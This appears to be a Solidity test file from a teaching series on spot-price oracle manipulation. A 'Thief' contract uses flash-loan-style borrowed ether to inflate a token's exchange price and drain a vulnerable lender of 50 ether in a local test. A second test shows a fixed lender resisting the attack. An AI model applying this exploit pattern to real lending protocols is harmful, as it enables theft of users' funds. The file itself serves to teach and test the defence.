// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test} from "forge-std/Test.sol";
import {Token} from "../src/Token.sol";
import {Exchange, Lender, BrokenLender, FixedLender} from "../src/05-SpotPrice.sol";

/// Starts with 900 borrowed ether and gives them back in the same transaction, like a flash loan.
contract Thief {
    function attack(Exchange exchange, Lender lender) external payable {
        Token token = exchange.token();
        token.approve(address(lender), type(uint256).max);
        token.approve(address(exchange), type(uint256).max);

        uint256 bought = exchange.buy{value: msg.value}(); // now one token "costs" 100 times more
        lender.borrow(1000 ether, address(lender).balance);
        exchange.sell(bought - 1000 ether);

        (bool ok,) = msg.sender.call{value: msg.value}("");
        require(ok, "loan not paid back");
    }

    receive() external payable {}
}

contract SpotPriceTest is Test {
    Token private token = new Token();
    Exchange private exchange = new Exchange{value: 100 ether}(token, 100_000 ether);
    Thief private thief = new Thief();

    receive() external payable {}

    function setUp() public {
        token.mint(address(exchange), 100_000 ether); // one token costs 0.001 ether
    }

    function test_broken_lender_loses_50_ether_for_1_ether_of_tokens() public {
        Lender lender = new BrokenLender{value: 50 ether}(exchange);
        skip(1 hours);
        thief.attack{value: 900 ether}(exchange, lender);
        assertEq(address(lender).balance, 0);
        assertGt(address(thief).balance, 48.9 ether);
        assertEq(token.balanceOf(address(lender)) / 1000, 1 ether); // 1000 tokens, worth about 1 ether again
        emit log_named_decimal_uint("stolen ether", address(thief).balance, 18);
    }

    function test_fixed_lender_uses_a_price_that_one_trade_cannot_move() public {
        Lender lender = new FixedLender{value: 50 ether}(exchange);
        skip(1 hours);
        vm.expectRevert("not enough collateral");
        thief.attack{value: 900 ether}(exchange, lender);
        assertEq(address(lender).balance, 50 ether);
        emit log_named_decimal_uint("stolen ether", address(thief).balance, 18);
    }
}
